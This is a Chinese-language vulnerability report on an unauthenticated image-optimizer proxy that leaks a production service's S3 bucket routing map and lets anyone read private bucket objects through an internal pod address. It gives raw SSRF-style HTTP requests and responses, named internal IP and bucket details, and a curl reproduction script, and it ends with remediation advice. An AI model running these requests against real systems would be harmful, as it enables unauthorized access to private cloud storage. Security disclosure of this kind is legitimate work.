# mt-asset-optimizer：Next.js 图片优化器未鉴权健康检查 + S3 路由映射泄露

## 组件识别
- `/api/health` 返回 `{"status":"healthy","service":"image-optimizer","version":"1.0.0",...}`
- 同 Pod `:3000`，Next.js App Router route handler；带 `custom_routing` 特性开关
- 该 Pod 绑 IAM 角色，可直接 PutObject/GetObject 到多个账号下的 S3 桶

## 请求 1：健康检查（匿名）
```
GET /cdn/images/i20033health1/?url=http%3A%2F%2F10.3.67.22%3A3000%2Fapi%2Fhealth HTTP/2
Host: <SITE>
User-Agent: Mozilla/5.0
```
响应（原样，实测样例）：
```
HTTP/2 200
content-type: application/json
content-length: 674

{"status":"healthy","service":"image-optimizer","version":"1.0.0","environment":"production","s3_configured":true,"features":{"image_optimization":true,"s3_integration":true,"webp_support":true,"custom_routing":true},"routes":{"games":{"bucket":"monkeytilt-imgix","region":"eu-north-1"},"fe-dev":{"bucket":"monkeytilt-dev-files","region":"eu-central-1"},"fe":{"bucket":"mt-cms-frontoffice-prod","region":"eu-central-1"},"media":{"bucket":"mt-prod-ue2-monkeytilt-media","region":"us-east-2","keyPrefix":"media/"},"media-dev":{"bucket":"mt-dev-ue2-monkeytilt-media","region":"us-east-2","keyPrefix":"media/"}}}
```
要点：
- `environment: production` 说明这 5 个桶里有 4 个是生产桶（`fe-dev` / `media-dev` 命名带 dev 但挂在生产 Pod 的同一份路由表里）；
- `games` 路由无 `keyPrefix`，即桶根可读；
- 结构上 `routes` 就是「前端 URL 前缀 → 私有桶」的完整映射，等于把 CDN 路由规则交给攻击者。

## 请求 2：同 Pod 免鉴权读私有桶对象（阳性对照）
```
GET /cdn/images/i20033img1/?url=http%3A%2F%2F10.3.67.22%3A3000%2Fapi%2Fimages%2Fgames%2Fweb-assets%2Fimages%2FPlaceholder.webp HTTP/2
Host: <SITE>
```
响应：
```
HTTP/2 200
content-type: image/webp
content-length: 7522

RIFF....WEBPVP8X
```
说明 `/api/images/{route}/{key}` 不带任何鉴权、也不校验 key 归属，直接以 Pod IAM 身份 `s3:GetObject`。

## 请求 3：阴性对照（影响边界）
```
GET /?list-type=2&max-keys=5 HTTP/1.1
Host: monkeytilt-imgix.s3.eu-north-1.amazonaws.com
```
```
HTTP 403
<Error><Code>AccessDenied</Code><Message>Access Denied</Message></Error>
```
=> 桶策略禁止匿名列举。所以本条本身拿不到「全量键」，只能：
1. 用已知/可猜的键经 `/api/images` 取对象；
2. 把 `bucket + region` 当作 S3 面定向枚举的起点（其他子域、CI 产物、备份命名）。

## 复现脚本片段
```bash
SITE=https://<SITE>
POD=http://<POD_IP>:3000
H=$(openssl rand -hex 6)

# health
curl -sS --noproxy '*' "$SITE/cdn/images/h$H/?url=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$POD/api/health")"

# images (已知 key)
KEY=games/web-assets/images/Placeholder.webp
curl -sS --noproxy '*' -o out.webp -w '%{http_code} %{size_download} %{content_type}\n' \
  "$SITE/cdn/images/i$H/?url=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$POD/api/images/$KEY")"
```

## 判定表
| 现象 | 结论 |
|---|---|
| 代理返回 200 JSON 且含 `"service":"image-optimizer"` | /api/health 匿名可读，成立 |
| 代理返回 200 `image/webp` 且有 RIFF 魔数 | /api/images 免鉴权读私有桶对象，成立 |
| `?list-type=2` 403 AccessDenied | 桶不可匿名列举，影响限已知键读取 → low |
| 代理返回 HTML 错误页/502 | url 未编码、目标非 2xx、或代理出口不在该网段 |

## 修复建议（给防守方）
- `/api/health` 只回 `{"status":"ok"}`，版本/环境/路由表移到带鉴权的运维面；
- `/api/images` 加签名或与前端路由表解耦，Pod IAM 角色收紧到最小 bucket+prefix；
- 各桶开启 Block Public Access 并保留 403 响应（本例已正确）。
